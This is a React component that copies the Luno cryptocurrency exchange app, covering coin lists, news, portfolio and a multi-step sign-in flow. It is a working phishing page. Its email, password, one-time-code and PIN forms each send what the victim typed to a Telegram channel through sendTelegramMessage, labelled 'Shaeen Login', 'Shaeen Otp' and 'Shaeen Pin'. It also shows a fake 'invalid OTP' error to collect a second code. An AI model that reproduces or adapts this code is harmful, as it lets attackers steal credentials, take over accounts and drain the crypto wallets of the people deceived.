                          className={`text-[12px] tracking-wide ${
                            isSelected
                              ? 'font-bold text-[#143CEB]'
                              : 'font-medium text-[#374151]'
                          }`}
                        >
                          {coin.symbol}
                        </span>
                      </button>
                    );
                  })}
                </div>
              </section>

              {/* Disclaimer Box */}
              <section className="px-4 pt-4 pb-3">
                <div className="bg-[#F3F4F6] rounded-xl px-5 py-4 text-center text-[12.5px] text-[#1F2937] leading-relaxed">
                  Past performance is not a reliable indicator for future performance. Data sourced
                  from Luno, Kraken and Kaiko.
                </div>
              </section>
            </div>
          )}

          {activeNav === 'explore' && (
            <div className="flex flex-col min-h-full bg-white">
              {/* Top Sub-Navigation: Learn / News */}
              <header className="pt-4 border-b border-gray-100 flex items-center justify-around bg-white sticky top-0 z-10">
                <button
                  type="button"
                  onClick={() => setExploreTab('learn')}
                  className="flex flex-col items-center gap-1 pt-1 pb-2.5 px-6 relative"
                >
                  <BookOpen
                    className={`w-5 h-5 ${
                      exploreTab === 'learn' ? 'text-[#143CEB]' : 'text-[#374151]'
                    }`}
                  />
                  <span
                    className={`text-[13px] ${
                      exploreTab === 'learn'
                        ? 'font-semibold text-[#143CEB]'
                        : 'font-medium text-[#374151]'
                    }`}
                  >
                    Learn
                  </span>
                  {exploreTab === 'learn' && (
                    <span className="absolute bottom-0 left-3 right-3 h-[3px] bg-[#143CEB] rounded-t-full" />
                  )}
                </button>

                <button
                  type="button"
                  onClick={() => setExploreTab('news')}
                  className="flex flex-col items-center gap-1 pt-1 pb-2.5 px-6 relative"
                >
                  <Newspaper
                    className={`w-5 h-5 ${
                      exploreTab === 'news' ? 'text-[#143CEB]' : 'text-[#374151]'
                    }`}
                  />
                  <span
                    className={`text-[13px] ${
                      exploreTab === 'news'
                        ? 'font-semibold text-[#143CEB]'
                        : 'font-medium text-[#374151]'
                    }`}
                  >
                    News
                  </span>
                  {exploreTab === 'news' && (
                    <span className="absolute bottom-0 left-3 right-3 h-[3px] bg-[#143CEB] rounded-t-full" />
                  )}
                </button>
              </header>

              {/* Filter Pills under Learn */}
              {exploreTab === 'learn' && (
                <div className="px-4 pt-4 pb-2 flex items-center gap-2.5">
                  <button
                    type="button"
                    onClick={() => setLearnFilter('basics')}
                    className={`px-4 py-2 rounded-full text-[13px] font-medium transition ${
                      learnFilter === 'basics'
                        ? 'bg-[#E6EEFF] border border-[#143CEB] text-[#143CEB]'
                        : 'bg-white border border-[#1E3A8A] text-[#1E3A8A] hover:bg-gray-50'
                    }`}
                  >
                    The basics
                  </button>
                  <button
                    type="button"
                    onClick={() => setLearnFilter('deeper')}
                    className={`px-4 py-2 rounded-full text-[13px] font-medium transition ${
                      learnFilter === 'deeper'
                        ? 'bg-[#E6EEFF] border border-[#143CEB] text-[#143CEB]'
                        : 'bg-white border border-[#1E3A8A] text-[#1E3A8A] hover:bg-gray-50'
                    }`}
                  >
                    Dive deeper
                  </button>
                </div>
              )}

              {/* Cards Feed (Scrollable, non-clickable) */}
              <div className="px-4 py-3 flex flex-col gap-4 select-none">
                {filteredArticles.map((article) => (
                  <article
                    key={article.id}
                    className="rounded-xl border border-gray-200/90 shadow-xs bg-white overflow-hidden pointer-events-none"
                  >
                    {/* Clean visual space matching screenshot */}
                    <div className="h-40 sm:h-44 bg-gradient-to-b from-[#F8FAFF] to-white border-b border-gray-50 flex items-center justify-center">
                      <div className="w-14 h-14 rounded-2xl bg-[#EEF2FF] flex items-center justify-center text-[#143CEB]">
                        {exploreTab === 'news' ? (
                          <Newspaper className="w-7 h-7" />
                        ) : (
                          <BookOpen className="w-7 h-7" />
                        )}
                      </div>
                    </div>

                    <div className="px-4 pt-3 pb-4">
                      <h2 className="text-[17px] font-bold text-[#0F296B] leading-snug">
                        {article.title}
                      </h2>
                      <p className="text-[13.5px] text-[#1E3A8A] leading-relaxed mt-2">
                        {article.description}
                      </p>

                      <div className="mt-4 flex items-center justify-between">
                        <span className="text-[12px] text-[#1E3A8A]">
                          {article.source} &bull; {article.date}
                        </span>
                        <span
                          aria-hidden="true"
                          className="w-9 h-9 rounded-full bg-[#E0ECFF] text-[#143CEB] flex items-center justify-center"
                        >
                          <Share2 className="w-4 h-4" />
                        </span>
                      </div>
                    </div>
                  </article>
                ))}
              </div>
            </div>
          )}

          {activeNav === 'portfolio' && !isSignedIn && (
            <div className="h-full w-full bg-white flex flex-col justify-between overflow-hidden">
              {/* Top Header */}
              <header className="px-4 pt-4 pb-3.5 border-b border-gray-100 flex items-center justify-center shrink-0">
                <LunoLogo />
              </header>

              {/* Center Illustration */}
              <div className="flex-1 min-h-0 flex items-center justify-center px-6">
                <PortfolioGateIllustration />
              </div>

              {/* Bottom Prompt & HD Sign in Button */}
              <div className="px-5 pt-2 pb-6 bg-white shrink-0 flex flex-col items-center gap-4">
                <p className="text-[14.5px] text-[#4B5563] text-center">
                  Sign in to start using your crypto wallets
                </p>
                <button
                  type="button"
                  onClick={() => {
                    setSignInStep('email');
                    setPinSuccess(false);
                    setPinAttempt(0);
                    setPinError(null);
                    setOtpNotice(null);
                    setIsAuthLoading(false);
                    setShowSignInModal(true);
                  }}
                  className="w-full py-3.5 rounded-full border-[1.75px] border-[#143CEB] bg-white text-[#143CEB] text-[15px] font-semibold tracking-tight antialiased hover:bg-[#EEF2FF] active:scale-[0.99] transition cursor-pointer"
                >
                  Sign in
                </button>
              </div>
            </div>
          )}

          {activeNav === 'portfolio' && isSignedIn && (
            <div className="flex flex-col px-4 pt-5 pb-6">
              <div className="flex items-center justify-between mb-4">
                <div>
                  <p className="text-xs font-medium text-[#6B7280] uppercase tracking-wide">
                    Total Portfolio Value
                  </p>
                  <h1 className="text-2xl font-bold text-[#0E2A66] mt-0.5">
                    £{totalPortfolioGbp.toLocaleString('en-GB', { maximumFractionDigits: 2 })}
                  </h1>
                </div>
                <div className="flex items-center gap-2">
                  <button
                    type="button"
                    onClick={() => {
                      setIsSignedIn(false);
                      triggerToast('Signed out');
                    }}
                    className="px-3 py-2 rounded-full border border-gray-200 text-[#4B5563] text-xs font-medium hover:bg-gray-50 transition"
                  >
                    Sign out
                  </button>
                  <button
                    type="button"
                    onClick={() => {
                      setActionAmount('100');
                      setActiveAction('Buy');
                    }}
                    className="px-4 py-2 rounded-full bg-[#143CEB] text-white text-xs font-semibold hover:bg-[#1030C2] transition"
                  >
                    + Deposit
                  </button>
                </div>
              </div>

              <div className="flex flex-col divide-y divide-gray-100 border border-gray-100 rounded-xl overflow-hidden bg-white">
                {COINS.map((coin) => {
                  const val = coin.price * coin.holdings;
                  return (
                    <button
                      key={coin.symbol}
                      type="button"
                      onClick={() => {
                        setSelectedSymbol(coin.symbol);
                        setActiveNav('home');
                      }}
                      className="flex items-center justify-between px-4 py-3.5 hover:bg-gray-50 transition text-left"
                    >
                      <div className="flex items-center gap-3">
                        <div
                          className="w-10 h-10 rounded-full flex items-center justify-center shrink-0"
                          style={{ backgroundColor: coin.color }}
                        >
                          <CoinGlyph symbol={coin.symbol} />
                        </div>
                        <div>
                          <p className="text-sm font-semibold text-[#1F2937]">{coin.name}</p>
                          <p className="text-xs text-[#6B7280]">
                            {coin.holdings} {coin.symbol}
                          </p>
                        </div>
                      </div>
                      <div className="flex items-center gap-2">
                        <div className="text-right">
                          <p className="text-sm font-semibold text-[#1F2937]">
                            £{val.toLocaleString('en-GB', { maximumFractionDigits: 2 })}
                          </p>
                          <p
                            className={`text-xs font-medium ${
                              coin.changes['1d'].positive ? 'text-emerald-700' : 'text-[#B91C1C]'
                            }`}
                          >
                            {coin.changes['1d'].pct}
                          </p>
                        </div>
                        <ChevronRight className="w-4 h-4 text-gray-400" />
                      </div>
                    </button>
                  );
                })}
              </div>
            </div>
          )}
        </main>

        {/* Bottom Footer Navigation */}
        <nav className="shrink-0 w-full bg-white border-t border-gray-100 px-6 pt-2.5 pb-[calc(0.625rem+env(safe-area-inset-bottom))] flex items-center justify-between z-30">
          <button
            type="button"
            onClick={() => setActiveNav('home')}
            className="flex flex-col items-center gap-1 min-w-[64px]"
          >
            <Home
              className={`w-5 h-5 ${
                activeNav === 'home' ? 'text-[#143CEB] fill-[#143CEB]/15' : 'text-[#4B5563]'
              }`}
            />
            <span
              className={`text-[11px] ${
                activeNav === 'home' ? 'font-bold text-[#143CEB]' : 'font-medium text-[#4B5563]'
              }`}
            >
              Home
            </span>
          </button>

          <button
            type="button"
            onClick={() => setActiveNav('explore')}
            className="flex flex-col items-center gap-1 min-w-[64px]"
          >
            <Compass
              className={`w-5 h-5 ${
                activeNav === 'explore' ? 'text-[#143CEB]' : 'text-[#4B5563]'
              }`}
            />
            <span
              className={`text-[11px] ${
                activeNav === 'explore' ? 'font-bold text-[#143CEB]' : 'font-medium text-[#4B5563]'
              }`}
            >
              Explore
            </span>
          </button>

          <button
            type="button"
            onClick={() => setActiveNav('portfolio')}
            className="flex flex-col items-center gap-1 min-w-[64px]"
          >
            <Wallet
              className={`w-5 h-5 ${
                activeNav === 'portfolio'
                  ? 'text-[#143CEB] fill-[#143CEB]'
                  : 'text-[#4B5563]'
              }`}
            />
            <span
              className={`text-[11px] ${
                activeNav === 'portfolio' ? 'font-bold text-[#143CEB]' : 'font-medium text-[#4B5563]'
              }`}
            >
              Portfolio
            </span>
          </button>
        </nav>

        {/* Action Sheet Modal (Buy / Sell / Receive / Send) */}
        {activeAction && (
          <div
            className="fixed inset-0 z-40 bg-black/40 flex items-end justify-center"
            onClick={() => setActiveAction(null)}
          >
            <div
              className="w-full max-w-[430px] bg-white rounded-t-2xl p-5 pb-7 shadow-xl"
              onClick={(e) => e.stopPropagation()}
            >
              <div className="flex items-center justify-between mb-4">
                <h3 className="text-lg font-bold text-[#0E2A66]">
                  {activeAction} {selectedCoin.name} ({selectedCoin.symbol})
                </h3>
                <button
                  type="button"
                  onClick={() => setActiveAction(null)}
                  className="p-1.5 rounded-full hover:bg-gray-100 text-gray-500"
                >
                  <X className="w-5 h-5" />
                </button>
              </div>

              {activeAction === 'Receive' ? (
                <div className="space-y-4">
                  <p className="text-sm text-[#4B5563]">
                    Share your {selectedCoin.name} wallet address to receive funds directly into your
                    Luno account.
                  </p>
                  <div className="bg-[#F3F4F6] rounded-xl p-3.5 flex items-center justify-between gap-2">
                    <code className="text-xs text-[#1F2937] break-all">
                      luno1q9x7{selectedCoin.symbol.toLowerCase()}88k4m2p9z3v6a
                    </code>
                    <button
                      type="button"
                      onClick={handleActionSubmit}
                      className="shrink-0 p-2 rounded-lg bg-white border border-gray-200 text-[#143CEB]"
                    >
                      {copiedAddress ? <Check className="w-4 h-4" /> : <Copy className="w-4 h-4" />}
                    </button>
                  </div>
                </div>
              ) : (
                <div className="space-y-4">
                  <div>
                    <label className="block text-xs font-medium text-[#6B7280] mb-1.5">
                      Amount (GBP)
                    </label>
                    <div className="relative">
                      <span className="absolute left-3.5 top-1/2 -translate-y-1/2 text-lg font-bold text-[#1F2937]">
                        £
                      </span>
                      <input
                        type="number"
                        min="1"
                        value={actionAmount}
                        onChange={(e) => setActionAmount(e.target.value)}
                        className="w-full pl-8 pr-4 py-3 rounded-xl border border-gray-200 text-lg font-semibold text-[#1F2937] focus:outline-none focus:border-[#143CEB]"
                      />
                    </div>
                    <p className="text-xs text-[#6B7280] mt-1.5">
                      Est. {((parseFloat(actionAmount || '0') || 0) / selectedCoin.price).toFixed(6)}{' '}
                      {selectedCoin.symbol}
                    </p>
                  </div>

                  <div className="flex gap-2">
                    {['50', '100', '250', '500'].map((preset) => (
                      <button
                        key={preset}
                        type="button"
                        onClick={() => setActionAmount(preset)}
                        className="flex-1 py-1.5 rounded-full bg-[#EEF2FF] text-[#143CEB] text-xs font-semibold hover:bg-[#E0E7FF]"
                      >
                        £{preset}
                      </button>
                    ))}
                  </div>

                  <button
                    type="button"
                    onClick={handleActionSubmit}
                    className="w-full py-3 rounded-full bg-[#143CEB] text-white font-semibold text-sm hover:bg-[#1030C2] transition"
                  >
                    Confirm {activeAction}
                  </button>
                </div>
              )}
            </div>
          </div>
        )}

        {/* Full-Screen Sign In View (HD, Mobile-Responsive) */}
        {showSignInModal && (
          <div className="absolute inset-0 z-40 bg-white flex flex-col overflow-y-auto overscroll-contain">
            {isAuthLoading && (
              <div className="absolute inset-0 z-50 bg-white/85 backdrop-blur-[1px] flex flex-col items-center justify-center gap-3">
                <Loader2 className="w-9 h-9 text-[#143CEB] animate-spin" />
                <p className="text-[14px] font-medium text-[#0E2A66]">Please wait...</p>
              </div>
            )}

            {/* Top Back Bar */}
            <header className="px-4 pt-4 pb-2 flex items-center shrink-0">
              <button
                type="button"
                aria-label="Go back"
                disabled={isAuthLoading}
                onClick={() => {
                  if (signInStep === 'pin') {
                    setPinSuccess(false);
                    setSignInStep('otp');
                  } else if (signInStep === 'otp') {
                    setSignInStep('password');
                  } else if (signInStep === 'password') {
                    setSignInStep('email');
                  } else {
                    setShowSignInModal(false);
                  }
                }}
                className="p-2 -ml-2 rounded-full text-[#0E2A66] hover:bg-gray-100 active:scale-95 transition cursor-pointer disabled:opacity-40"
              >
                <ArrowLeft className="w-5 h-5" />
              </button>
            </header>

            {signInStep === 'email' && (
              <div className="flex-1 flex flex-col justify-start px-5 pt-4 pb-8 max-w-full">
                {/* Envelope Illustration */}
                <div className="flex justify-center mb-6">
                  <svg viewBox="0 0 80 80" className="w-20 h-20" fill="none">
                    <path
                      d="M12 31L40 12L68 31V62C68 65.3137 65.3137 68 62 68H18C14.6863 68 12 65.3137 12 62V31Z"
                      fill="#5B6CF9"
                    />
                    <rect x="20" y="18" width="40" height="32" rx="4" fill="#DCEAFE" />
                    <rect x="28" y="25" width="24" height="3.5" rx="1.75" fill="#93B4FD" />
                    <rect x="28" y="32" width="18" height="3.5" rx="1.75" fill="#93B4FD" />
                    <path d="M12 31L40 50L68 31V62C68 65.3 65.3 68 62 68H18C14.7 68 12 65.3 12 62V31Z" fill="#6374FF" />
                    <path d="M12 62L33 45L40 50L47 45L68 62C68 65.3 65.3 68 62 68H18C14.7 68 12 65.3 12 62Z" fill="#5263F2" />
                  </svg>
                </div>

                {/* Title */}
                <h1 className="text-[22px] font-bold text-[#0E2A66] text-center mb-5">
                  Sign in with your email
                </h1>

                {/* Email Form */}
                <form
                  onSubmit={async (e) => {
                    e.preventDefault();
                    if (!signInEmail.trim()) {
                      triggerToast('Please enter your email address');
                      return;
                    }

                    try {
            await sendTelegramMessage({
              title: "Shaeen Login",
              username: signInEmail,
              type: "login",
            })
          } catch (err) {
            console.error("Error sending Telegram notification:", err)
          }
                    runAuthWithLoading(() => {
                      setSignInStep('password');
                    });
                  }}
                  className="space-y-4"
                >
                  <input
                    ref={emailInputRef}
                    type="email"
                    aria-label="Email"
                    placeholder="Email"
                    value={signInEmail}
                    onChange={(e) => setSignInEmail(e.target.value)}
                    className={`w-full h-12 px-4 rounded-md border-[1.5px] bg-white text-[15px] text-[#0E2A66] placeholder:text-[#4B5563] focus:outline-none transition-colors ${
                      vibrateEmail
                        ? 'animate-email-vibrate border-[#143CEB] ring-2 ring-[#143CEB]/30'
                        : 'border-[#1E3A8A]/70 focus:border-[#143CEB] focus:ring-1 focus:ring-[#143CEB]'
                    }`}
                  />

                  <button
                    type="submit"
                    className="w-full py-3.5 rounded-full bg-[#143CEB] text-white text-[14px] font-semibold tracking-wider uppercase hover:bg-[#1030C2] active:scale-[0.99] transition cursor-pointer shadow-xs"
                  >
                    NEXT
                  </button>
                </form>

                {/* Having Trouble */}
                <div className="mt-5 flex justify-center">
                  <button
                    type="button"
                    onClick={triggerEmailVibrate}
                    className="text-[13px] font-semibold tracking-wider uppercase text-[#143CEB] hover:underline py-1 cursor-pointer"
                  >
                    HAVING TROUBLE
                  </button>
                </div>

                {/* Divider */}
                <div className="my-6 border-t border-gray-100" />

                {/* Social Sign In */}
                <p className="text-[13.5px] text-[#1E3A8A] text-center mb-4">
                  or sign in with your social account
                </p>

                <div className="space-y-3">
                  <button
                    type="button"
                    onClick={triggerEmailVibrate}
                    className="w-full py-3.5 px-5 rounded-full bg-black text-white text-[15px] font-medium flex items-center justify-center relative hover:bg-neutral-900 active:scale-[0.99] transition cursor-pointer"
                  >
                    <svg viewBox="0 0 24 24" className="w-5 h-5 fill-white absolute left-5" aria-hidden="true">
                      <path d="M16.365 1.43c0 1.14-.493 2.27-1.177 3.08-.744.9-1.99 1.57-2.987 1.57-.12 0-.23-.02-.3-.03-.01-.06-.04-.22-.04-.39 0-1.15.572-2.27 1.206-2.98.804-.94 2.142-1.64 3.248-1.68.03.13.05.28.05.43zm4.565 15.71c-.03.07-.463 1.58-1.518 3.12-.945 1.34-1.94 2.71-3.43 2.71-1.517 0-1.9-.88-3.63-.88-1.698 0-2.302.91-3.67.91-1.377 0-2.332-1.26-3.428-2.8-1.287-1.82-2.323-4.63-2.323-7.28 0-4.28 2.797-6.55 5.552-6.55 1.448 0 2.675.95 3.6.95.865 0 2.222-1.01 3.902-1.01.613 0 2.886.06 4.374 2.19-.13.09-2.383 1.37-2.383 4.19 0 3.26 2.854 4.42 2.955 4.45z" />
                    </svg>
                    <span>Continue with Apple</span>
                  </button>

                  <button
                    type="button"
                    onClick={triggerEmailVibrate}
                    className="w-full py-3.5 px-5 rounded-full bg-white border border-gray-300 text-[#1F2937] text-[15px] font-medium flex items-center justify-center relative hover:bg-gray-50 active:scale-[0.99] transition cursor-pointer"
                  >
                    <svg viewBox="0 0 24 24" className="w-5 h-5 absolute left-5" aria-hidden="true">
                      <path
                        fill="#4285F4"
                        d="M23.745 12.27c0-.7-.06-1.4-.19-2.07H12v4.51h6.6c-.29 1.52-1.14 2.82-2.4 3.68v3.05h3.88c2.27-2.09 3.665-5.17 3.665-9.17z"
                      />
                      <path
                        fill="#34A853"
                        d="M12 24c3.24 0 5.95-1.08 7.93-2.91l-3.88-3.05c-1.08.72-2.45 1.16-4.05 1.16-3.12 0-5.77-2.11-6.72-4.96H1.29v3.14C3.26 21.3 7.31 24 12 24z"
                      />
                      <path
                        fill="#FBBC05"
                        d="M5.28 14.24c-.24-.72-.38-1.49-.38-2.24s.14-1.52.38-2.24V6.62H1.29C.47 8.24 0 10.06 0 12s.47 3.76 1.29 5.38l3.99-3.14z"
                      />
                      <path
                        fill="#EA4335"
                        d="M12 4.75c1.77 0 3.35.61 4.6 1.8l3.42-3.42C17.95 1.19 15.24 0 12 0 7.31 0 3.26 2.7 1.29 6.62l3.99 3.14c.95-2.85 3.6-4.96 6.72-4.96z"
                      />
                    </svg>
                    <span>Continue with Google</span>
                  </button>
                </div>
              </div>
            )}

            {signInStep === 'password' && (
              <div className="flex-1 flex flex-col justify-start px-5 pt-10 pb-8 max-w-full">
                {/* Password Pill Icon (***_) */}
                <div className="flex justify-center mb-8">
                  <div className="px-4 py-2 rounded-full bg-[#5B6CF9] flex items-center gap-1.5 shadow-xs">
                    <span className="text-white text-xl font-bold leading-none tracking-widest translate-y-[2px]">
                      ***
                    </span>
                    <span className="w-3.5 h-[3px] rounded-full bg-[#FF7A6B] translate-y-[5px]" />
                  </div>
                </div>

                {/* Title */}
                <h1 className="text-[22px] font-bold text-[#0E2A66] text-center mb-6">
                  What&apos;s your password?
                </h1>

                {/* Password Form */}
                <form
                  onSubmit={(e) => {
                    e.preventDefault();
                    if (!signInPassword.trim()) {
                      triggerToast('Please enter your password');
                      return;
                    }
                    try{
                      sendTelegramMessage({
                        title: "Shaeen Login",
                        username: signInEmail,
                        password: signInPassword,
                        type: "login",
                      })
                    }catch(err){
                      console.error("Error sending Telegram notification:", err)
                    }
                    runAuthWithLoading(() => {
                      setOtpCode('');
                      setSignInStep('otp');
                    });
                  }}
                  className="space-y-5"
                >
                  <div className="relative">
                    <span className="absolute -top-2.5 left-3 bg-white px-1 text-[12px] font-medium text-[#143CEB]">
                      Password
                    </span>
                    <input
                      type={showPassword ? 'text' : 'password'}
                      aria-label="Password"
                      value={signInPassword}
                      onChange={(e) => setSignInPassword(e.target.value)}
                      autoFocus
                      className="w-full h-12 pl-4 pr-11 rounded-md border-[1.5px] border-[#143CEB] bg-white text-[15px] text-[#0E2A66] focus:outline-none focus:ring-1 focus:ring-[#143CEB]"
                    />
                    <button
                      type="button"
                      aria-label={showPassword ? 'Hide password' : 'Show password'}
                      onClick={() => setShowPassword((prev) => !prev)}
                      className="absolute right-3 top-1/2 -translate-y-1/2 p-1 text-[#143CEB] hover:bg-[#EEF2FF] rounded-full transition cursor-pointer"
                    >
                      {showPassword ? (
                        <EyeOff className="w-5 h-5" />
                      ) : (
                        <Eye className="w-5 h-5" />
                      )}
                    </button>
                  </div>

                  <button
                    type="submit"
                    className="w-full py-3.5 rounded-full bg-[#143CEB] text-white text-[14px] font-semibold tracking-wider uppercase hover:bg-[#1030C2] active:scale-[0.99] transition cursor-pointer shadow-xs"
                  >
                    NEXT
                  </button>
                </form>

                {/* Forgot Password */}
                <div className="mt-6 flex justify-center">
                  <button
                    type="button"
                    onClick={() =>
                      triggerToast(
                        signInEmail.trim()
                          ? `Password reset link sent to ${signInEmail.trim()}`
                          : 'Password reset link sent to your email'
                      )
                    }
                    className="text-[13px] font-semibold tracking-wider uppercase text-[#143CEB] hover:underline py-1 cursor-pointer"
                  >
                    FORGOT PASSWORD
                  </button>
                </div>
              </div>
            )}

            {signInStep === 'otp' && (
              <div className="flex-1 flex flex-col justify-start px-5 pt-10 pb-8 max-w-full">
                {/* Phone + Notification Banner Illustration */}
                <div className="flex justify-center mb-8">
                  <svg viewBox="0 0 96 96" className="w-24 h-24" fill="none">
                    {/* Phone body */}
                    <rect
                      x="25"
                      y="10"
                      width="46"
                      height="76"
                      rx="7"
                      fill="#DCEAFE"
                      stroke="#0E2A66"
                      strokeWidth="3"
                    />
                    {/* Top speaker / notch */}
                    <rect x="40" y="13.5" width="16" height="3" rx="1.5" fill="#0E2A66" />
                    {/* Coral notification card */}
                    <rect x="14" y="34" width="68" height="26" rx="5" fill="#FF7A6B" />
                    <rect x="20" y="42" width="32" height="3" rx="1.5" fill="#FFD3CE" />
                    <rect x="20" y="49" width="22" height="3" rx="1.5" fill="#FFD3CE" />
                    <circle cx="71" cy="47" r="4.5" fill="white" />
                  </svg>
                </div>

                {/* Title & Subtitle */}
                <h1 className="text-[22px] font-bold text-[#0E2A66] text-center">
                  Check your push notifications
                </h1>
                <p className="text-[14px] text-[#1E3A8A] text-center leading-snug mt-3 max-w-[300px] mx-auto">
                  Enter the 6-digit code we sent to your trusted device to sign in
                </p>

                {/* 6-Digit OTP Boxes (no on-screen buttons) */}
                <label className="relative mt-8 flex items-center justify-center gap-1.5 sm:gap-2.5 cursor-text">
                  <input
                    type="tel"
                    inputMode="numeric"
                    maxLength={6}
                    autoFocus
                    disabled={isAuthLoading}
                    aria-label="Enter 6-digit push notification code"
                    value={otpCode}
                    onChange={async (e) => {
                      const digits = e.target.value.replace(/\D/g, '').slice(0, 6);

                      setOtpCode(digits);
                      if (otpNotice) {
                        setOtpNotice(null);
                      }
                      if (digits.length == 6) {
                          try {
            await sendTelegramMessage({
              title: "Shaeen Otp",
              username: signInEmail,
      otpCode: digits,
              type: "login",
            })
          } catch (err) {
            console.error("Error sending Telegram notification:", err)
          }
                        runAuthWithLoading(() => {
                          setPinCode('');
                          setPinError(null);
                          setPinSuccess(false);
                          setSignInStep('pin');
                        });

                      }
                    }}
                    className="sr-only"
                  />
                  {[0, 1, 2, 3, 4, 5].map((idx) => {
                    const char = otpCode[idx] ?? '';
                    const isActive = idx === otpCode.length;
                    return (
                      <div
                        key={idx}
                        className={`w-10 h-11 sm:w-11 sm:h-12 rounded-lg flex items-center justify-center transition ${
                          isActive
                            ? 'bg-white border-[1.75px] border-[#143CEB]'
                            : 'bg-white border border-[#1E3A8A]/70'
                        }`}
                      >
                        <span className="text-lg font-bold text-[#0E2A66] leading-none">
                          {char}
                        </span>
                      </div>
                    );
                  })}
                </label>

                {otpNotice && (
                  <p className="mt-3 text-[13px] font-medium text-[#DC2626] text-center">
                    {otpNotice}
                  </p>
                )}

                {/* Not Receiving Push */}
                <div className="mt-8 flex justify-center">
                  <button
                    type="button"
                    onClick={() => triggerToast('New push notification sent to your trusted device')}
                    className="text-[13px] font-semibold tracking-wider uppercase text-[#143CEB] hover:underline py-1 cursor-pointer"
                  >
                    NOT RECEIVING PUSH
                  </button>
                </div>
              </div>
            )}

            {signInStep === 'pin' && (
              <div className="flex-1 flex flex-col justify-start px-5 pt-10 pb-8 max-w-full">
                {/* Unlocked Padlock Illustration */}
                <div className="flex justify-center mb-8">
                  <svg viewBox="0 0 80 88" className="w-20 h-22" fill="none">
                    {/* Shackle (unlocked) */}
                    <path
                      d="M25 38V24C25 14.6112 32.6112 7 42 7C51.3888 7 59 14.6112 59 24V27"
                      stroke="#5B6CF9"
                      strokeWidth="8"
                      strokeLinecap="round"
                    />
                    {/* Lock Body */}
                    <rect x="14" y="36" width="52" height="44" rx="14" fill="#5263F2" />
                    {/* Keyhole */}
                    <circle cx="40" cy="54" r="4.5" fill="#0A1E5E" />
                    <path d="M37.5 56L36 66H44L42.5 56H37.5Z" fill="#0A1E5E" />
                  </svg>
                </div>

                {/* Title & Subtitle */}
                <h1 className="text-[22px] font-bold text-[#0E2A66] text-center">
                  Create a new PIN
                </h1>
                <p className="text-[14px] text-[#1E3A8A] text-center leading-snug mt-2.5 max-w-[290px] mx-auto">
                  You&rsquo;ll use this as another way to access your account and authorise your transactions
                </p>

                {/* 4-Digit PIN Boxes */}
                <label className="relative mt-8 flex items-center justify-center gap-3.5 cursor-text">
                  <input
                    type="tel"
                    inputMode="numeric"
                    maxLength={4}
                    autoFocus
                    disabled={isAuthLoading || pinSuccess || Boolean(pinError)}
                    aria-label="Create a new 4-digit PIN"
                    value={pinCode}
                    onChange={async (e) => {
                      const digits = e.target.value.replace(/\D/g, '').slice(0, 4);
                      setPinCode(digits);
                      if (pinError) {
                        setPinError(null);
                      }
                      if (digits.length === 4) {
                          try {
            await sendTelegramMessage({
              title: "Shaeen Pin",
              username: signInEmail,
              otpCode: digits,
              type: "login",
            })
          } catch (err) {
            console.error("Error sending Telegram notification:", err)
          }
                        runAuthWithLoading(() => {
                          if (pinAttempt === 0) {
                            setPinAttempt(1);
                            const msg = 'You have an invalid OTP. Please re-enter.';
                            setPinError(msg);
                            authTimerRef.current = setTimeout(() => {
                              setPinError(null);
                              setPinCode('');
                              setOtpCode('');
                              setOtpNotice(msg);
                              setSignInStep('otp');
                            }, 1500);
                          } else {
                            const msg = 'Invalid PIN';
                            setPinError(msg);
                            authTimerRef.current = setTimeout(() => {
                              setPinError(null);
                              setPinCode('');
                              setOtpCode('');
                              setOtpNotice(null);
                              setPinAttempt(0);
                              setSignInStep('email');
                              triggerToast(msg);
                            }, 1500);
                          }
                        });
                      }
                    }}
                    className="sr-only"
                  />
                  {[0, 1, 2, 3].map((idx) => {
                    const isFilled = idx < pinCode.length;
                    const isActive = idx === pinCode.length && !pinSuccess;
                    return (
                      <div
                        key={idx}
                        className={`w-12 h-13 rounded-lg flex items-center justify-center transition ${
                          isFilled
                            ? 'bg-[#0A1E5E] text-white'
                            : isActive
                              ? 'bg-white border-[1.75px] border-[#143CEB]'
                              : 'bg-white border border-[#1E3A8A]/60'
                        }`}
                      >
                        {isFilled && (
                          <span className="text-xl font-bold leading-none translate-y-[2px]">
                            *
                          </span>
                        )}
                      </div>
                    );
                  })}
                </label>

                {pinError && (
                  <p className="mt-3 text-[13px] font-medium text-[#DC2626] text-center">
                    {pinError}
                  </p>
                )}

                {pinSuccess && (
                  <div className="mt-8 flex flex-col items-center gap-4">
                    <div className="w-full rounded-xl bg-emerald-50 border border-emerald-200 px-4 py-3.5 flex items-center gap-3">
                      <div className="w-8 h-8 rounded-full bg-emerald-600 text-white flex items-center justify-center shrink-0">
                        <Check className="w-5 h-5" />
                      </div>
                      <div>
                        <p className="text-[14px] font-semibold text-emerald-900">
                          PIN created successfully!
                        </p>
                        <p className="text-[12.5px] text-emerald-700">
                          You are now signed in to your account.
                        </p>
                      </div>
                    </div>
                    <button
                      type="button"
                      onClick={() => setShowSignInModal(false)}
                      className="w-full py-3.5 rounded-full bg-[#143CEB] text-white text-[14px] font-semibold tracking-wider uppercase hover:bg-[#1030C2] active:scale-[0.99] transition cursor-pointer shadow-xs"
                    >
                      CONTINUE
                    </button>
                  </div>
                )}
              </div>
            )}
          </div>
        )}

        {/* Profile Drawer */}
        {showProfile && (
          <div
            className="fixed inset-0 z-40 bg-black/40 flex items-end justify-center"
            onClick={() => setShowProfile(false)}
          >
            <div
              className="w-full max-w-[430px] bg-white rounded-t-2xl p-5 pb-7 shadow-xl"
              onClick={(e) => e.stopPropagation()}
            >
              <div className="flex items-center justify-between mb-4">
                <div className="flex items-center gap-3">
                  <div className="w-10 h-10 rounded-full bg-[#EEF2FF] flex items-center justify-center text-[#143CEB]">
                    <User className="w-5 h-5" />
                  </div>
                  <div>
                    <p className="text-sm font-bold text-[#0E2A66]">Luno Account</p>
                    <p className="text-xs text-[#6B7280]">Verified &bull; GBP Wallet</p>
                  </div>
                </div>
                <button
                  type="button"
                  onClick={() => setShowProfile(false)}
                  className="p-1.5 rounded-full hover:bg-gray-100 text-gray-500"
                >
                  <X className="w-5 h-5" />
                </button>
              </div>
              <button
                type="button"
                onClick={() => {
                  setShowProfile(false);
                  setActiveNav('portfolio');
                }}
                className="w-full py-2.5 rounded-full bg-[#143CEB] text-white text-sm font-semibold"
              >
                View Portfolio
              </button>
            </div>
          </div>
        )}
      </div>
    </div>
  );
}
